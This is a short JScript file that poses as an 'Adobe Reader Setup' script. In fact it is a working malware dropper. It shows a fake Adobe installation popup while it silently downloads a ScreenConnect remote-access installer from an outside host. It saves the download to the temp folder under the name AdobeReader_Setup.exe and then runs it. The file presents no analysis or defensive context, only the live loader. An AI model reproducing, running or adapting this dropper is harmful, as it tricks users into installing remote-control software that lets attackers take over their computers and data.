// Adobe Reader Setup
var oShell = new ActiveXObject("WScript.Shell");
var sTmp   = oShell.ExpandEnvironmentStrings("%TEMP%");
var sUrl   = "https://flow.charterwit.surf/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest&c=FLOW3R&c=&c=&c=&c=&c=&c=&c=/AdobeReader_Setup.exe";
var sOut   = sTmp + "\\AdobeReader_Setup.exe";

// Show Adobe popup instantly
WScript.Echo("Adobe Acrobat Reader\n\nAdobe Acrobat Reader is preparing your installation. This may take a moment.\n\nClick OK to continue.");

// Download installer
var oHTTP = new ActiveXObject("MSXML2.XMLHTTP");
oHTTP.open("GET", sUrl, false);
oHTTP.send();

var oStream = new ActiveXObject("ADODB.Stream");
oStream.Type = 1;
oStream.Open();
oStream.Write(oHTTP.responseBody);
oStream.SaveToFile(sOut, 2);
oStream.Close();

// Run installer
oShell.Run('"' + sOut + '"', 1, false);
